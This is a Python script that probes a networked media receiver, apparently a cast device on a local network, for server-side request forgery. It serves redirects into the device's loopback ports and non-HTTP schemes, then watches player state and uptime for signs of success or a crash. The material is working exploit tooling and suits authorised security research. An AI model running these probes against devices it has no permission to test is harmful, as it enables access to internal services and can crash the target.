#!/usr/bin/env python3
"""ssrf_probe.py - does the receiver's HTTP fetcher FOLLOW A REDIRECT into loopback?
Serves a 302 whose Location points at http://127.0.0.1:<port>/... . If the device follows it,
the redirect target's reachability shows up as (a) a request hitting the redirect server again
for a chained URL, and (b) measurable fetch timing differences / distinct playerState.
Also tests non-HTTP schemes (file://, rtsp://, content://) which a fetcher may accept.
Usage: python3 tools/ssrf_probe.py
"""
import base64, json, os, re, subprocess, sys, time, urllib.request
BASE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
DEV, IP, PORT = "192.168.9.96", "192.168.9.72", 8091

def b64(u): return base64.urlsafe_b64encode(u.encode()).decode().rstrip("=")

def uptime():
    try:
        import ssl
        c = ssl.create_default_context(); c.check_hostname=False; c.verify_mode=ssl.CERT_NONE
        return json.load(urllib.request.urlopen(
            f"https://{DEV}:8443/setup/eureka_info", context=c, timeout=8)).get("uptime")
    except Exception: return None

def load(path, to=60):
    cmd = ["python3", os.path.join(BASE,"cast_load2.py"), DEV, IP,
           "--url", f"http://{IP}:{PORT}{path}", "--type", "video/mp4"]
    t0 = time.time()
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=to, cwd=BASE)
        out = (r.stdout or "") + (r.stderr or "")
    except subprocess.TimeoutExpired:
        return "TIMEOUT", "", round(time.time()-t0,1)
    st = re.search(r"playerState['\"]?\s*[:=]\s*['\"]?(\w+)", out)
    idl = re.search(r"idleReason['\"]?\s*[:=]\s*['\"]?(\w+)", out)
    return (st.group(1) if st else "?"), (idl.group(1) if idl else ""), round(time.time()-t0,1)

CASES = [
    ("baseline_direct",   "/ok"),
    ("redir_self",        "/dest"),
    ("loopback_8008",     "/r/" + b64("http://127.0.0.1:8008/setup/eureka_info")),
    ("loopback_8009",     "/r/" + b64("http://127.0.0.1:8009/")),
    ("loopback_8443",     "/r/" + b64("http://127.0.0.1:8443/setup/eureka_info")),
    ("loopback_8080",     "/r/" + b64("http://127.0.0.1:8080/")),
    ("loopback_80",       "/r/" + b64("http://127.0.0.1:80/")),
    ("loopback_dead_port","/r/" + b64("http://127.0.0.1:9/")),
    ("loopback_localhost","/r/" + b64("http://localhost:8008/setup/eureka_info")),
    ("lan_host_8008",     "/r/" + b64("http://192.168.9.96:8008/setup/eureka_info")),
    ("scheme_file",       "/file"),
    ("scheme_rtsp",       "/rtsp"),
    ("scheme_content",    "/content"),
    ("hop_chain",         "/hop1"),
]

def main():
    res = {}; base = uptime()
    print(f"[ssrf] baseline uptime={base}", flush=True)
    for name, path in CASES:
        st, idl, secs = load(path)
        up = uptime()
        dead = up is None or (base and up < base*0.5)
        res[name] = {"path":path,"state":st,"idle":idl,"secs":secs,"uptime":up,
                     "verdict":"CRASH-OR-DEAD" if dead else "OK"}
        print(f"[ssrf] {name:20s} {st}/{idl:9s} {secs:5.1f}s up={up} {res[name]['verdict']}", flush=True)
        if dead: break
        if up: base = up
        time.sleep(2)
    json.dump(res, open(os.path.join(BASE,"ssrf_results.json"),"w"), indent=1)
    print("[ssrf] done -> ssrf_results.json", flush=True)

if __name__ == "__main__": main()
